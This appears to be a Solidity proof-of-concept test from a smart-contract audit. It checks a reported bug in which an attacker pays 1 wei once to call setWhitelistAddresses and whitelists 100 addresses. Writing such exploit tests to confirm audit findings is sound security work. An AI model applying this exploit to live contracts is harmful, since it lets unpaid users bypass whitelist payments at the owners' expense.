// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        vm.deal(attacker, 1 ether);

        address[] memory addrs = new address[](100);
        for (uint256 i = 0; i < 100; i++) {
            addrs[i] = address(uint160(0x1000 + i));
        }

        // Report claims a single msg.value payment whitelists the whole array.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call{value: 1 wei}(
            abi.encodeWithSignature("setWhitelistAddresses(address[])", addrs)
        );
        assertTrue(ok, "attacker could not reach setWhitelistAddresses");

        for (uint256 i = 0; i < 100; i++) {
            assertTrue(blueprint.isWhitelistUser(addrs[i]), "address not whitelisted");
        }
    }
}
